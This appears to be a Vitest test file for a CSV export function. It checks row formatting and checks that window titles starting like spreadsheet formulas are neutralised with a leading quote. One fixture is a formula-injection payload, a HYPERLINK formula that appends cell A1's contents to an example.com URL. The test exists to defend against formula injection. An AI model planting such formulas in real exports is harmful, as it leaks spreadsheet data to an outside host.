import { describe, expect, it, vi } from 'vitest';
import { toCsv } from '../app/exportFile';

vi.mock('electron');

describe('toCsv', () => {
    it('writes a header and one line per row', () => {
        const csv = toCsv([{ app: 'Code', title: 'index.ts' }]);

        expect(csv).toBe('app;title\nCode;index.ts\n');
    });

    it('keeps a title that starts like a formula from running in a spreadsheet', () => {
        const csv = toCsv([
            { app: 'Chrome', title: '=HYPERLINK("https://example.com/?"&A1,"Click")' },
            { app: 'Chrome', title: '+1 555 0100' },
            { app: 'Chrome', title: '-2+3' },
            { app: 'Chrome', title: '@SUM(1,1)' },
        ]);

        const titles = csv
            .trim()
            .split('\n')
            .slice(1)
            .map((line) => line.slice('Chrome;'.length));
        for (const title of titles) {
            expect(title.replace(/^"/, '').startsWith("'")).toBe(true);
        }
    });
});
